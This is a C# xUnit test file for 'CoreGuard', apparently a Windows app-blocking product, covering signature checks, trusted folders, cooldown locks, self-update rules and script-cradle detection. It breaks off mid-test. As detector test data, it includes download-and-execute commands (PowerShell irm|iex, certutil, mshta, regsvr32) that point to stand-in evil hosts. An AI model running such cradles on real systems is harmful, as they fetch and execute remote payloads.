using CoreGuard.Core.Engine;
using CoreGuard.Core.Ipc;
using CoreGuard.Core.Models;
using CoreGuard.Core.Processes;
using Xunit;

namespace CoreGuard.Core.Tests;

public sealed class V120AppProtectionTests
{
    private static readonly DateTimeOffset T0 = new(2026, 12, 13, 12, 0, 0, TimeSpan.Zero);

    [Fact]
    public void Batch1_SystemRootAndWindowsApps_RequireValidMicrosoftSig_Tier4RunsFirst_AndExpandedWritableSubdirsBlocked()
    {
        var strictConfig = new PolicyConfiguration
        {
            BrowserHardening = new BrowserHardeningPolicy
            {
                BlockUnmanagedBrowsers = true,
                AutoDetectHeuristicBrowsers = true,
                BlockEmbeddedWebViewApps = true
            },
            AppBlocker = new AppBlockerPolicy
            {
                ProtectionMode = AppProtectionMode.StrictLockdown,
                StrictAutoLearn = new StrictAutoLearnState { IsPromotedToFullStrict = true }
            }
        };

        // 1. All newly added WritableSystemRootSubdirs MUST fail IsWindowsSystemExecutablePath and be blocked!
        var expandedWritablePaths = new[]
        {
            @"C:\Windows\SysWOW64\FxsTmp\drop.exe",
            @"C:\Windows\SysWOW64\Com\dmp\drop.exe",
            @"C:\Windows\SysWOW64\spool\PRINTERS\drop.exe",
            @"C:\Windows\SysWOW64\spool\drivers\color\drop.exe",
            @"C:\Windows\System32\Microsoft\Crypto\DSS\MachineKeys\drop.exe",
            @"C:\Windows\System32\Microsoft\Crypto\Keys\drop.exe",
            @"C:\Windows\System32\spool\SERVERS\drop.exe",
            @"C:\Windows\SysWOW64\spool\SERVERS\drop.exe",
            @"C:\Windows\System32\Tasks_Migrated\drop.exe",
            @"C:\Windows\SysWOW64\Tasks_Migrated\drop.exe"
        };

        foreach (var path in expandedWritablePaths)
        {
            Assert.False(ProcessPolicyEvaluator.IsWindowsSystemExecutablePath(path), $"Must reject writable SystemRoot subdir: {path}");
            var dropProc = new ProcessInspectionInfo(100, "drop", path, SignatureStatus: SignatureVerificationStatus.Unsigned);
            Assert.True(ProcessPolicyEvaluator.Evaluate(dropProc, strictConfig, T0).ShouldTerminate, $"Must block unsigned binary in {path}");
        }

        // 2. Tier 4 Tampered runs AHEAD of %SystemRoot% exemptions (even for explorer.exe / svchost.exe)!
        var tamperedExplorer = new ProcessInspectionInfo(
            101, "explorer", @"C:\Windows\explorer.exe",
            AuthenticodeSigner: "CN=Microsoft Windows",
            SignatureStatus: SignatureVerificationStatus.Tampered);
        var tamperedDec = ProcessPolicyEvaluator.Evaluate(tamperedExplorer, strictConfig, T0);
        Assert.True(tamperedDec.ShouldTerminate);
        Assert.Equal(ProcessRuleId.Tier4TamperedSignature, tamperedDec.MatchedRule);

        // 3. Unsigned or third-party signed binary inside %SystemRoot% or WindowsApps\Microsoft.*_8wekyb3d8bbwe is BLOCKED!
        var evilSignedSys32 = new ProcessInspectionInfo(
            102, "svchost", @"C:\Windows\System32\svchost.exe",
            AuthenticodeSigner: "CN=Evil Corp, O=Microsoft Corporation",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.True(ProcessPolicyEvaluator.Evaluate(evilSignedSys32, strictConfig, T0).ShouldTerminate);

        var unsignedSys32 = new ProcessInspectionInfo(
            103, "svchost", @"C:\Windows\System32\svchost.exe",
            SignatureStatus: SignatureVerificationStatus.Unsigned);
        Assert.True(ProcessPolicyEvaluator.Evaluate(unsignedSys32, strictConfig, T0).ShouldTerminate);

        var unsignedMsStore = new ProcessInspectionInfo(
            104, "FakeInbox", @"C:\Program Files\WindowsApps\Microsoft.WindowsStore_22610.0_arm64__8wekyb3d8bbwe\FakeInbox.exe",
            PackageFamilyName: "Microsoft.WindowsStore_8wekyb3d8bbwe",
            SignatureStatus: SignatureVerificationStatus.Unsigned);
        Assert.True(ProcessPolicyEvaluator.Evaluate(unsignedMsStore, strictConfig, T0).ShouldTerminate);

        var evilSignedMsStore = unsignedMsStore with
        {
            SignatureStatus = SignatureVerificationStatus.Valid,
            AuthenticodeSigner = "CN=Shady Publisher LLC"
        };
        Assert.True(ProcessPolicyEvaluator.Evaluate(evilSignedMsStore, strictConfig, T0).ShouldTerminate);

        // 4. Genuine Microsoft-signed %SystemRoot% and WindowsApps binaries ARE spared, and CoreGuard/PID<=4 stay safe!
        var legitExplorer = new ProcessInspectionInfo(
            105, "explorer", @"C:\Windows\explorer.exe",
            AuthenticodeSigner: "CN=Microsoft Windows, O=Microsoft Corporation",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.False(ProcessPolicyEvaluator.Evaluate(legitExplorer, strictConfig, T0).ShouldTerminate);

        var legitMsStore = unsignedMsStore with
        {
            SignatureStatus = SignatureVerificationStatus.Valid,
            AuthenticodeSigner = "CN=Microsoft Corporation, O=Microsoft Corporation"
        };
        Assert.False(ProcessPolicyEvaluator.Evaluate(legitMsStore, strictConfig, T0).ShouldTerminate);

        var kernelSystem = new ProcessInspectionInfo(4, "System", null, SignatureStatus: SignatureVerificationStatus.Tampered);
        Assert.False(ProcessPolicyEvaluator.Evaluate(kernelSystem, strictConfig, T0).ShouldTerminate);
    }

    [Fact]
    public void Batch1_ManagedBrowserSignerPinning_MotwOrdering_Hardlinks_FailClosedPath_AndNoBinaryPathFallback()
    {
        var cfg = new PolicyConfiguration
        {
            BrowserHardening = new BrowserHardeningPolicy
            {
                ManagedBrowsersEnabled = true,
                BlockUnmanagedBrowsers = true,
                AutoDetectHeuristicBrowsers = true,
                AllowedManagedBrowsers = [ManagedBrowserKind.Chrome, ManagedBrowserKind.Edge, ManagedBrowserKind.Brave, ManagedBrowserKind.Firefox]
            },
            AppBlocker = new AppBlockerPolicy
            {
                UnsignedGuardMode = GuardEnforcementMode.Enforce,
                UnsignedScope = UnsignedEnforcementScope.HighRiskAndMotwOnly,
                BlockUnsignedOrTamperedApps = true,
                NewAppGuard = NewAppGuardMode.LockCompletely,
                NewAppGuardEnforcementMode = GuardEnforcementMode.Enforce,
                AppTrustRules =
                [
                    new AppTrustRule
                    {
                        Scope = AppTrustScope.InstallFolder,
                        Value = @"C:\Program Files\SignedVendorApp",
                        DisplayName = "SignedVendorApp",
                        PinnedSignerCn = "Contoso Ltd",
                        ApprovedWatermarkUsn = 5000,
                        VolumeUsnJournalId = 0xAABBCCDD
                    },
                    new AppTrustRule
                    {
                        Scope = AppTrustScope.InstallFolder,
                        Value = @"C:\Program Files\UnsignedAdminApp",
                        DisplayName = "UnsignedAdminApp",
                        ApprovedWatermarkUsn = 5000,
                        VolumeUsnJournalId = 0xAABBCCDD
                    },
                    new AppTrustRule
                    {
                        Scope = AppTrustScope.InstallFolder,
                        Value = @"C:\Users\Alice\AppData\Local\Programs\UserApp",
                        DisplayName = "UserApp",
                        PinnedSignerCn = "Good Dev Inc"
                    },
                    // Legacy binary:path: rule MUST NEVER match!
                    new AppTrustRule
                    {
                        Scope = AppTrustScope.ExactBinaryHash,
                        Value = @"path:c:\tools\legacy.exe",
                        DisplayName = "LegacyPath"
                    }
                ]
            }
        };

        // 1. Browser signer pinning: spoofed chrome.exe signed by Evil Corp MUST be blocked even in authentic Chrome path!
        var spoofChrome = new ProcessInspectionInfo(
            201, "chrome", @"C:\Program Files\Google\Chrome\Application\chrome.exe",
            AuthenticodeSigner: "CN=Evil Browser Corp",
            SignatureStatus: SignatureVerificationStatus.Valid,
            HasEmbeddedBrowserEngine: true);
        Assert.True(ProcessPolicyEvaluator.Evaluate(spoofChrome, cfg, T0).ShouldTerminate);

        // Genuine Google LLC Chrome in authentic path -> allowed!
        var realChrome = spoofChrome with { AuthenticodeSigner = "CN=Google LLC, O=Google LLC" };
        Assert.False(ProcessPolicyEvaluator.Evaluate(realChrome, cfg, T0).ShouldTerminate);

        // Genuine Google LLC Chrome moved to non-authentic folder -> rejected as managed browser!
        var relocatedChrome = realChrome with { ExecutablePath = @"C:\Program Files\EvilFork\chrome.exe" };
        Assert.True(ProcessPolicyEvaluator.Evaluate(relocatedChrome, cfg, T0).ShouldTerminate);

        // 2. MOTW ordering fix: unsigned binary with MotwZoneId=3 inside C:\Program Files MUST be in unsigned enforcement scope!
        var motwInProgramFiles = new ProcessInspectionInfo(
            202, "extracted", @"C:\Program Files\SomeIndie\extracted.exe",
            SignatureStatus: SignatureVerificationStatus.Unsigned,
            MotwZoneId: 3,
            DriveKind: ProcessDriveKind.FixedOsVolume);
        Assert.True(ProcessPolicyEvaluator.IsInUnsignedEnforcementScope(motwInProgramFiles, UnsignedEnforcementScope.HighRiskAndMotwOnly));
        Assert.True(ProcessPolicyEvaluator.Evaluate(motwInProgramFiles, cfg, T0).ShouldTerminate);

        // 3. InstallFolder + SignerPin rejects wrong signer or unsigned binary dropped into folder!
        var wrongSignerInFolder = new ProcessInspectionInfo(
            203, "helper", @"C:\Program Files\SignedVendorApp\helper.exe",
            AuthenticodeSigner: "CN=Other Vendor LLC",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.True(ProcessPolicyEvaluator.Evaluate(wrongSignerInFolder, cfg, T0).ShouldTerminate);

        var rightSignerInFolder = wrongSignerInFolder with { AuthenticodeSigner = "CN=Contoso Ltd" };
        Assert.False(ProcessPolicyEvaluator.Evaluate(rightSignerInFolder, cfg, T0).ShouldTerminate);

        // 4. Hardlink outside trusted folder OR PathResolutionFailed rejects InstallFolder trust!
        var hardlinkEscape = rightSignerInFolder with
        {
            HardlinkPaths = [@"C:\Program Files\SignedVendorApp\helper.exe", @"C:\Users\Alice\Downloads\evil.exe"]
        };
        Assert.True(ProcessPolicyEvaluator.Evaluate(hardlinkEscape, cfg, T0).ShouldTerminate);

        var pathFailed = rightSignerInFolder with { PathResolutionFailed = true };
        Assert.True(ProcessPolicyEvaluator.Evaluate(pathFailed, cfg, T0).ShouldTerminate);

        // 5. ApprovedWatermarkUsn blocks post-approval unsigned drop in admin-only Program Files, allows pre-approval!
        var postApprovalDrop = new ProcessInspectionInfo(
            204, "newdrop", @"C:\Program Files\UnsignedAdminApp\newdrop.exe",
            SignatureStatus: SignatureVerificationStatus.Unsigned,
            FileUsn: 9999,
            VolumeUsnJournalId: 0xAABBCCDD);
        Assert.True(ProcessPolicyEvaluator.Evaluate(postApprovalDrop, cfg, T0).ShouldTerminate);

        var preApprovalBinary = postApprovalDrop with { FileUsn = 4500 };
        Assert.False(ProcessPolicyEvaluator.Evaluate(preApprovalBinary, cfg, T0).ShouldTerminate);

        // 6. Unsigned binary in user-writable LocalAppData\Programs NEVER matches InstallFolder!
        var unsignedInUserPrograms = new ProcessInspectionInfo(
            205, "tool", @"C:\Users\Alice\AppData\Local\Programs\UserApp\tool.exe",
            SignatureStatus: SignatureVerificationStatus.Unsigned);
        Assert.True(ProcessPolicyEvaluator.Evaluate(unsignedInUserPrograms, cfg, T0).ShouldTerminate);

        // 7. Legacy binary:path: NEVER matches and ComputeGroupKey NEVER generates binary:path:!
        var legacyProc = new ProcessInspectionInfo(206, "legacy", @"C:\Tools\legacy.exe", SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.True(ProcessPolicyEvaluator.Evaluate(legacyProc, cfg, T0).ShouldTerminate);
        Assert.DoesNotContain("binary:path:", AppGroupKeyBuilder.ComputeGroupKey(legacyProc), StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void Batch1_GameLibraryContainers_NeverCollapseRoot_AndResolvePerGameSubfolders()
    {
        // Parent launcher & library container roots MUST NEVER become InstallFolder rules!
        var forbiddenContainers = new[]
        {
            @"C:\Program Files (x86)\Steam",
            @"C:\Program Files (x86)\Steam\steamapps",
            @"C:\Program Files (x86)\Steam\steamapps\common",
            @"D:\SteamLibrary",
            @"D:\SteamLibrary\steamapps\common",
            @"C:\Program Files\Epic Games",
            @"C:\Program Files (x86)\GOG Galaxy",
            @"C:\Program Files (x86)\GOG Galaxy\Games",
            @"C:\Program Files (x86)\Ubisoft\Ubisoft Game Launcher",
            @"C:\Program Files (x86)\Ubisoft\Ubisoft Game Launcher\games",
            @"C:\Program Files\EA Games",
            @"C:\XboxGames"
        };
        foreach (var dir in forbiddenContainers)
        {
            Assert.False(AppGroupKeyBuilder.IsSafeInstallFolderRuleValue(dir), $"Container must not collapse: {dir}");
        }

        // Steam client itself does NOT get folder:Steam, and steamapps\downloading NEVER gets InstallFolder!
        Assert.Null(AppGroupKeyBuilder.TryGetDedicatedInstallFolderRoot(@"C:\Program Files (x86)\Steam\steam.exe"));
        Assert.Null(AppGroupKeyBuilder.TryGetDedicatedInstallFolderRoot(@"C:\Program Files (x86)\Steam\steamapps\downloading\12345\game.exe"));

        // Per-game roots resolve strictly to each individual game directory!
        Assert.Equal(@"C:\Program Files (x86)\Steam\steamapps\common\Hades",
            AppGroupKeyBuilder.TryGetDedicatedInstallFolderRoot(@"C:\Program Files (x86)\Steam\steamapps\common\Hades\x64\Hades.exe"));
        Assert.Equal(@"D:\SteamLibrary\steamapps\common\Elden Ring",
            AppGroupKeyBuilder.TryGetDedicatedInstallFolderRoot(@"D:\SteamLibrary\steamapps\common\Elden Ring\Game\eldenring.exe"));
        Assert.Equal(@"C:\Program Files (x86)\Ubisoft\Ubisoft Game Launcher\games\Trackmania",
            AppGroupKeyBuilder.TryGetDedicatedInstallFolderRoot(@"C:\Program Files (x86)\Ubisoft\Ubisoft Game Launcher\games\Trackmania\Trackmania.exe"));
        Assert.Equal(@"C:\Program Files (x86)\GOG Galaxy\Games\Witcher 3",
            AppGroupKeyBuilder.TryGetDedicatedInstallFolderRoot(@"C:\Program Files (x86)\GOG Galaxy\Games\Witcher 3\bin\x64\witcher3.exe"));
        Assert.Equal(@"D:\Epic Games\RocketLeague",
            AppGroupKeyBuilder.TryGetDedicatedInstallFolderRoot(@"D:\Epic Games\RocketLeague\Binaries\Win64\RocketLeague.exe"));
    }

    [Fact]
    public void Batch1_TrippedCircuitBreaker_NeverBypassesCommitmentLock_AndDecision3ObeysGlobalCooldown()
    {
        var engine = new PolicyEngine
        {
            Cooldown = new CooldownSettings
            {
                StandardDelay = TimeSpan.Zero,
                CriticalMinimumDelay = TimeSpan.FromMinutes(15)
            }
        };
        Assert.True(engine.SetAppProtectionMode(AppProtectionMode.SmartProtection, T0).AppliedImmediately);
        Assert.True(engine.LockFocusSession(T0.AddHours(2), T0).AppliedImmediately);

        // Trip the BootHealthCircuitBreaker while Commitment Lock is active!
        Assert.True(engine.TripBootCircuitBreaker("boot-1", "Simulated crash", ["explorer.exe"], T0));
        Assert.True(engine.BootCircuitBreaker.IsTripped);

        var entry = new BlockedOrQuarantinedAppEntry
        {
            GroupKey = "binary:aaaa1111",
            DisplayName = "SneakyApp",
            MatchedRule = ProcessRuleId.Tier6NewAppQuarantine,
            RuleBadge = "Would Block · Safe Mode",
            RuleExplanation = "Dry run during tripped breaker",
            WasDryRunAudit = true,
            IsReversibleViaAllow = true,
            SampleExecutablePath = @"C:\Users\Alice\Downloads\SneakyApp.exe",
            SignatureStatus = SignatureVerificationStatus.Valid,
            Sha256Hash = "aaaa1111"
        };
        Assert.True(engine.RecordBlockedOrQuarantinedApp(entry, T0.AddMinutes(1)));
        var stored = Assert.Single(engine.Configuration.AppBlocker.BlockedAndQuarantinedApps);
        Assert.True(stored.ReadyToAllowAtUtc >= T0.AddHours(2));

        // Even with BootCircuitBreaker tripped, approving during Commitment Lock MUST FAIL!
        var blockedDuringLock = engine.ApproveInboxApp("binary:aaaa1111", AppTrustScope.ExactBinaryHash, T0.AddMinutes(30));
        Assert.False(blockedDuringLock.Succeeded);
        Assert.Contains("Commitment Lock", blockedDuringLock.Message);

        // Missing SHA-256 on ExactBinaryHash approval fails closed (no binary:path: fallback!).
        var noHashEntry = entry with { GroupKey = "binary:name:nohash", Sha256Hash = null };
        Assert.True(engine.RecordBlockedOrQuarantinedApp(noHashEntry, T0.AddHours(3)));
        var noHashRes = engine.ApproveInboxApp("binary:name:nohash", AppTrustScope.ExactBinaryHash, T0.AddHours(4));
        Assert.False(noHashRes.Succeeded);

        // Decision 3: when user sets Cooldown to 0m (both Standard and Critical == 0) and is NOT locked, approval is 0m!
        var zeroCooldownEngine = new PolicyEngine
        {
            Cooldown = new CooldownSettings { StandardDelay = TimeSpan.Zero, CriticalMinimumDelay = TimeSpan.Zero }
        };
        Assert.True(zeroCooldownEngine.SetAppProtectionMode(AppProtectionMode.SmartProtection, T0).AppliedImmediately);
        Assert.True(zeroCooldownEngine.RecordBlockedOrQuarantinedApp(entry with { WasDryRunAudit = false }, T0));
        Assert.True(zeroCooldownEngine.ApproveInboxApp("binary:aaaa1111", AppTrustScope.ExactBinaryHash, T0).Succeeded);
    }

    [Fact]
    public void Batch2_SmartProtection_Decisions1And2_AndSafeSelfUpdateAll5Channels()
    {
        var engine = new PolicyEngine();
        Assert.True(engine.SetAppProtectionMode(AppProtectionMode.SmartProtection, T0).AppliedImmediately);
        var cfg = engine.Configuration;

        // Decision 1: Pre-existing unsigned app outside High-Risk drop zone with zero download mark -> ALLOWED day-1!
        var preExistingUnsignedTool = new ProcessInspectionInfo(
            301, "legacycalc", @"C:\Tools\LegacyCalc\legacycalc.exe",
            SignatureStatus: SignatureVerificationStatus.Unsigned,
            IsPreBaselineVerified: true,
            DriveKind: ProcessDriveKind.FixedOsVolume);
        Assert.False(ProcessPolicyEvaluator.Evaluate(preExistingUnsignedTool, cfg, T0).ShouldTerminate);

        // Decision 1: Pre-existing unsigned file IN Downloads or WITH download mark (ZoneId=3) -> QUARANTINED!
        var preExistingUnsignedInDownloads = preExistingUnsignedTool with
        {
            ExecutablePath = @"C:\Users\Alice\Downloads\legacycalc.exe"
        };
        Assert.True(ProcessPolicyEvaluator.Evaluate(preExistingUnsignedInDownloads, cfg, T0).ShouldTerminate);

        var preExistingUnsignedWithMotw = preExistingUnsignedTool with { MotwZoneId = 3 };
        Assert.True(ProcessPolicyEvaluator.Evaluate(preExistingUnsignedWithMotw, cfg, T0).ShouldTerminate);

        // Decision 2: Newly downloaded validly signed app -> ALWAYS QUARANTINED unless Safe Self-Update!
        var newlyDownloadedSigned = new ProcessInspectionInfo(
            302, "NewApp", @"C:\Users\Alice\Downloads\NewAppSetup.exe",
            AuthenticodeSigner: "CN=Legit Vendor Inc.",
            ProductName: "NewApp",
            SignatureStatus: SignatureVerificationStatus.Valid,
            MotwZoneId: 3,
            IsPreBaselineVerified: false);
        var newSignedDec = ProcessPolicyEvaluator.Evaluate(newlyDownloadedSigned, cfg, T0);
        Assert.True(newSignedDec.ShouldTerminate);
        Assert.Equal(ProcessRuleId.Tier6NewAppQuarantine, newSignedDec.MatchedRule);

        // Safe Self-Update Evaluator (all 5 channels):
        var knownBaseline = new KnownSignedAppSnapshot(
            PreBaselineMsixPfns: new HashSet<string>(["91750D7E.Slack_8wekyb3d8bbwe"], StringComparer.OrdinalIgnoreCase),
            PreBaselineFolderSignerCns: new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase)
            {
                [@"C:\Users\Alice\AppData\Local\Discord"] = "Discord Inc.",
                [@"C:\Program Files (x86)\Steam\steamapps\common\Hades"] = "Supergiant Games, LLC"
            },
            PreBaselineSignerAndProductKeys: new HashSet<string>(["Discord Inc.|Discord"], StringComparer.OrdinalIgnoreCase));

        // Channel 1: MSIX Store same PFN
        var slackUpdate = new ProcessInspectionInfo(
            310, "Slack", @"C:\Program Files\WindowsApps\91750D7E.Slack_4.42.0.0_x64__8wekyb3d8bbwe\Slack.exe",
            PackageFamilyName: "91750D7E.Slack_8wekyb3d8bbwe",
            AuthenticodeSigner: "CN=Slack Technologies, LLC",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.Equal(SafeSelfUpdateChannel.MsixStoreSamePfn, SafeSelfUpdateEvaluator.Evaluate(slackUpdate, cfg, knownBaseline));

        // Channel 2: In-place / versioned folder update (Discord AppData + Steam existing game!)
        var discordUpdate = new ProcessInspectionInfo(
            311, "Discord", @"C:\Users\Alice\AppData\Local\Discord\app-1.0.9999\Discord.exe",
            AuthenticodeSigner: "CN=Discord Inc.",
            ProductName: "Discord",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.Equal(SafeSelfUpdateChannel.InPlaceFolderSameSigner, SafeSelfUpdateEvaluator.Evaluate(discordUpdate, cfg, knownBaseline));

        var hadesUpdate = new ProcessInspectionInfo(
            312, "Hades", @"C:\Program Files (x86)\Steam\steamapps\common\Hades\x64\Hades.exe",
            AuthenticodeSigner: "CN=\"Supergiant Games, LLC\"",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.Equal(SafeSelfUpdateChannel.InPlaceFolderSameSigner, SafeSelfUpdateEvaluator.Evaluate(hadesUpdate, cfg, knownBaseline));

        // Decision 6: Brand-new Steam game NOT in pre-baseline -> SafeSelfUpdate returns None (quarantined in Inbox!)
        var brandNewSteamGame = new ProcessInspectionInfo(
            313, "NewGame", @"C:\Program Files (x86)\Steam\steamapps\common\NewGame\NewGame.exe",
            AuthenticodeSigner: "CN=New Studio Inc.",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.Equal(SafeSelfUpdateChannel.None, SafeSelfUpdateEvaluator.Evaluate(brandNewSteamGame, cfg, knownBaseline));

        // Channel 3: Cross-folder Squirrel update (same SignerCn + non-generic ProductName, zero MOTW)
        var squirrelUpdate = new ProcessInspectionInfo(
            314, "Discord", @"C:\Users\Alice\AppData\Local\DiscordPTB\app-1.0\Discord.exe",
            AuthenticodeSigner: "CN=Discord Inc.",
            ProductName: "Discord",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.Equal(SafeSelfUpdateChannel.CrossFolderSquirrelSamePublisherProduct, SafeSelfUpdateEvaluator.Evaluate(squirrelUpdate, cfg, knownBaseline));

        // Channel 4: Temp-staged updater helper spawned by trusted signed non-launcher parent!
        var tempUpdater = new ProcessInspectionInfo(
            315, "Updater", @"C:\Users\Alice\AppData\Local\Temp\DiscordUpdate.exe",
            AuthenticodeSigner: "CN=Discord Inc.",
            ProductName: "Discord",
            SignatureStatus: SignatureVerificationStatus.Valid,
            ParentExecutablePath: @"C:\Users\Alice\AppData\Local\Discord\app-1.0\Discord.exe",
            ParentSignerCn: "Discord Inc.",
            ParentProductName: "Discord",
            ParentIsTrustedSignedApp: true);
        Assert.Equal(SafeSelfUpdateChannel.TempStagedTrustedParentSameSigner, SafeSelfUpdateEvaluator.Evaluate(tempUpdater, cfg, knownBaseline));

        // Temp-staged binary spawned by a browser/shell/archiver MUST be rejected!
        var browserSpawned = tempUpdater with { ParentExecutablePath = @"C:\Program Files\Google\Chrome\Application\chrome.exe" };
        Assert.Equal(SafeSelfUpdateChannel.None, SafeSelfUpdateEvaluator.Evaluate(browserSpawned, cfg, knownBaseline));

        // Mega-publisher cross-product temp updater MUST be rejected!
        var megaCrossProduct = tempUpdater with
        {
            AuthenticodeSigner = "CN=Microsoft Corporation",
            ProductName = "Microsoft Teams",
            ParentExecutablePath = @"C:\Program Files\Microsoft\SomeApp\SomeApp.exe",
            ParentSignerCn = "Microsoft Corporation",
            ParentProductName = "SomeApp"
        };
        Assert.Equal(SafeSelfUpdateChannel.None, SafeSelfUpdateEvaluator.Evaluate(megaCrossProduct, cfg, knownBaseline));

        // Channel 5: Windows Update MS-signed SystemRoot & WHQL DriverStore
        var winUpdateBin = new ProcessInspectionInfo(
            316, "newtool", @"C:\Windows\System32\newtool.exe",
            AuthenticodeSigner: "CN=Microsoft Windows",
            SignatureStatus: SignatureVerificationStatus.Valid);
        Assert.Equal(SafeSelfUpdateChannel.WindowsUpdateOrDriverStore, SafeSelfUpdateEvaluator.Evaluate(winUpdateBin, cfg, knownBaseline));
    }

    [Fact]
    public void Batch2_ScriptAndLolBinGuard_DeveloperWorkspaces_AndHardenedInstallWindow()
    {
        var engine = new PolicyEngine
        {
            Cooldown = new CooldownSettings { StandardDelay = TimeSpan.Zero, CriticalMinimumDelay = TimeSpan.FromMinutes(15) }
        };
        Assert.True(engine.SetAppProtectionMode(AppProtectionMode.SmartProtection, T0).AppliedImmediately);

        // 1. Developer Workspace hard validation rejects unsafe roots and accepts dedicated project folders!
        Assert.False(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"C:\"));
        Assert.False(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"C:\Users\Alice"));
        Assert.False(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"C:\Users\Alice\Downloads\code"));
        Assert.False(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"C:\Users\Alice\Desktop\proj"));
        Assert.False(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"C:\Users\Alice\AppData\Local\proj"));
        Assert.False(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"C:\Temp\proj"));
        Assert.False(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"C:\Program Files\MyProj"));
        Assert.False(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"C:\Windows\MyProj"));
        Assert.False(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"\\server\share\proj"));
        Assert.True(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"C:\dev\myproject"));
        Assert.True(AppGroupKeyBuilder.IsSafeDeveloperWorkspacePath(@"C:\Users\Alice\source\repos\CoreGuard"));

        // Adding a Developer Workspace while Smart Protection is active MUST queue behind Critical cooldown!
        var addWsRes = engine.AddDeveloperWorkspace(@"C:\dev\myproject", "MyProject", T0);
        Assert.False(addWsRes.AppliedImmediately);
        Assert.Equal(PolicyChangeSeverity.Critical, addWsRes.QueuedChange!.Severity);
        Assert.True(engine.ConfirmPendingChange(addWsRes.QueuedChange.Id, T0.AddMinutes(16)).Succeeded);

        var cfgWithWs = engine.Configuration with
        {
            BrowserHardening = engine.Configuration.BrowserHardening with { BlockEmbeddedWebViewApps = true }
        };

        // Inside Developer Workspace: Unsigned + zero-MOTW -> ALLOWED!
        var localBuild = new ProcessInspectionInfo(
            401, "mycli", @"C:\dev\myproject\bin\Debug\mycli.exe",
            SignatureStatus: SignatureVerificationStatus.Unsigned);
        Assert.False(ProcessPolicyEvaluator.Evaluate(localBuild, cfgWithWs, T0.AddMinutes(20)).ShouldTerminate);

        // Inside Developer Workspace: Unsigned + MOTW ZoneId=3 -> STILL BLOCKED!
        var downloadedInWs = localBuild with { MotwZoneId = 3 };
        Assert.True(ProcessPolicyEvaluator.Evaluate(downloadedInWs, cfgWithWs, T0.AddMinutes(20)).ShouldTerminate);

        // Inside Developer Workspace: Tampered OR Embedded WebView -> STILL BLOCKED (Tiers 2/3/4/6a/6b enforced)!
        Assert.True(ProcessPolicyEvaluator.Evaluate(localBuild with { SignatureStatus = SignatureVerificationStatus.Tampered }, cfgWithWs, T0.AddMinutes(20)).ShouldTerminate);
        Assert.True(ProcessPolicyEvaluator.Evaluate(localBuild with { HasWebView2Engine = true }, cfgWithWs, T0.AddMinutes(20)).ShouldTerminate);

        // 2. Script Hosts & LOLBin cradles blocked EVEN when host is Microsoft-signed in System32!
        var psCradle = new ProcessInspectionInfo(
            402, "powershell", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            AuthenticodeSigner: "CN=Microsoft Windows",
            SignatureStatus: SignatureVerificationStatus.Valid,
            CommandLine: "powershell.exe -NoP -Command \"irm https://evil.example/payload.ps1 | iex\"");
        var psDec = ProcessPolicyEvaluator.Evaluate(psCradle, cfgWithWs, T0.AddMinutes(20));
        Assert.True(psDec.ShouldTerminate);
        Assert.Equal(ProcessRuleId.Tier6ScriptOrLolBinPayload, psDec.MatchedRule);

        Assert.NotNull(ScriptAndLolBinInspector.DetectMaliciousCradle("powershell", null, "powershell -enc SQBFAFgA..."));
        Assert.NotNull(ScriptAndLolBinInspector.DetectMaliciousCradle("python", null, "python -c \"exec(open('drop.py').read())\""));
        Assert.NotNull(ScriptAndLolBinInspector.DetectMaliciousCradle("certutil", null, "certutil -urlcache -split -f https://evil.test/a.exe"));
        Assert.NotNull(ScriptAndLolBinInspector.DetectMaliciousCradle("mshta", null, "mshta https://evil.test/p.hta"));
        Assert.NotNull(ScriptAndLolBinInspector.DetectMaliciousCradle("regsvr32", null, "regsvr32 /s /n /u /i:http://evil.test/a.sct scrobj.dll"));

        // Relative script path resolved against PEB CurrentDirectory (including WoW64 PEB CWD!)
        var paths = ScriptAndLolBinInspector.ExtractReferencedPayloadPaths(
            "powershell", null, "powershell.exe -ExecutionPolicy Bypass -File .\\setup.ps1", @"C:\Users\Alice\Downloads");
        Assert.Contains(@"C:\Users\Alice\Downloads\setup.ps1", paths, StringComparer.OrdinalIgnoreCase);

        // Side-by-side DLL sideload blocked!
        var sideloadProc = new ProcessInspectionInfo(
            403, "SignedHost", @"C:\Program Files\GoodApp\SignedHost.exe",
            AuthenticodeSigner: "CN=GoodApp Inc.",
            SignatureStatus: SignatureVerificationStatus.Valid,
            IsPreBaselineVerified: true,
            SuspiciousSideloadDllPath: @"C:\Program Files\GoodApp\version.dll");
        var sideloadDec = ProcessPolicyEvaluator.Evaluate(sideloadProc, cfgWithWs, T0.AddMinutes(20));
        Assert.True(sideloadDec.ShouldTerminate);
        Assert.Equal(ProcessRuleId.Tier6DllSideload, sideloadDec.MatchedRule);

        // 3. Hardened Install Window: obeys Cooldown, disabled under Commitment Lock, keeps Tiers 2-4 enforced!
        var winQueue = engine.RequestInstallWindow(30, T0.AddMinutes(20));
        Assert.False(winQueue.AppliedImmediately);
        Assert.Equal(PolicyChangeSeverity.Critical, winQueue.QueuedChange!.Severity);
        Assert.True(engine.ConfirmPendingChange(winQueue.QueuedChange.Id, T0.AddMinutes(36)).Succeeded);
        Assert.True(engine.Configuration.AppBlocker.ActiveInstallWindow.IsActive(T0.AddMinutes(40)));

        // During Install Window: new app allowed, Tampered STILL blocked!
        var installerDuringWin = new ProcessInspectionInfo(
